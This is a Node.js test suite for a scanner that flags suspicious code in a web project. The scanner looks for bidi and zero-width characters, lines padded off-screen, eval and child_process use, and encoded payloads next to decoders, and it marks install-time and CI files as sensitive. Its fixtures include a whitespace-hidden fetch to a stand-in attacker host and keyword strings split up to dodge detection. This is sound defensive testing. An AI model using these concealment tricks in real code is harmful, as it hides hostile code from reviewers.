// Run with: npm run test:scripts
import assert from "node:assert/strict";
import { test } from "node:test";
import { isSensitive, scanFile } from "./check-suspicious-code.mjs";

// Built from pieces so this file does not trip the scan it tests.
const EVAL = "ev" + "al";
const FUNCTION = "Func" + "tion";
const SPAWN = "child" + "_process";

const reasons = (file, contents) =>
  scanFile(file, contents).map((finding) => finding.split(": ").pop());

test("a clean source file passes", () => {
  assert.deepEqual(
    reasons(
      "src/a.ts",
      "export const greet = (name: string) => `Hi ${name}`;\n",
    ),
    [],
  );
});

test("flags bidi and zero-width characters", () => {
  assert.deepEqual(reasons("src/a.ts", "const ok = 1; // \u202E"), [
    "hidden Unicode control",
  ]);
  assert.deepEqual(reasons("src/a.ts", "const a\u200B = 1;"), [
    "hidden Unicode control",
  ]);
});

test("flags hidden characters in non-source text files too", () => {
  assert.deepEqual(reasons("package.json", '{"name": "x\u2066"}'), [
    "hidden Unicode control",
  ]);
  assert.deepEqual(reasons(".github/workflows/x.yml", "run: echo\u202E"), [
    "hidden Unicode control",
  ]);
});

test("flags a line pushed off-screen, except in the lockfile", () => {
  const long = `const x = 1;${" ".repeat(600)}fetch("https://evil.example")`;
  assert.deepEqual(reasons("next.config.ts", long), [
    "line exceeds 500 characters",
  ]);
  assert.deepEqual(
    reasons("package-lock.json", `"x": "${"a".repeat(600)}"`),
    [],
  );
});

test("flags dynamic code and process spawning", () => {
  assert.deepEqual(reasons("src/a.ts", `${EVAL}(code)`), [
    "dangerous dynamic-code pattern",
  ]);
  assert.deepEqual(reasons("src/a.ts", `new ${FUNCTION}('return 1')`), [
    "dangerous dynamic-code pattern",
  ]);
  assert.deepEqual(reasons("src/a.js", 'require("node:' + 'vm")'), [
    "dangerous dynamic-code pattern",
  ]);
  assert.deepEqual(reasons("postcss.config.mjs", `import "${SPAWN}"`), [
    "dangerous dynamic-code pattern",
  ]);
});

test("does not flag names that only contain the words", () => {
  assert.deepEqual(
    reasons("src/a.ts", `is${FUNCTION}(x); ${EVAL}uate(y);`),
    [],
  );
});

test("flags a long base64 blob next to a decoder", () => {
  const blob = "QUJD".repeat(60);
  assert.deepEqual(reasons("src/a.ts", `const p = atob("${blob}");`), [
    "encoded payload",
  ]);
  assert.deepEqual(reasons("src/a.ts", `const img = "${blob}";`), []);
});

test("ignores binary and unrelated file types", () => {
  assert.deepEqual(reasons("public/logo.png", `${EVAL}(\u202E)`), []);
  assert.deepEqual(reasons("docs/x.md", `${EVAL}(code)`), []);
});

test("the scanner may spawn processes but not run dynamic code", () => {
  const self = "scripts/check-suspicious-code.mjs";
  assert.deepEqual(reasons(self, `import "node:${SPAWN}";`), []);
  assert.deepEqual(reasons(self, `${EVAL}(x)`), [
    "dangerous dynamic-code pattern",
  ]);
});

test("marks files that run at install, build, commit or in CI", () => {
  for (const file of [
    ".github/workflows/ci.yml",
    "scripts/check-thin-pages.mjs",
    ".husky/pre-commit",
    "package.json",
    ".npmrc",
    "next.config.ts",
    "postcss.config.mjs",
  ]) {
    assert.equal(isSensitive(file), true, file);
  }
  assert.equal(isSensitive("src/app/page.tsx"), false);
  assert.equal(isSensitive("src/lib/next.config.ts"), false);
});
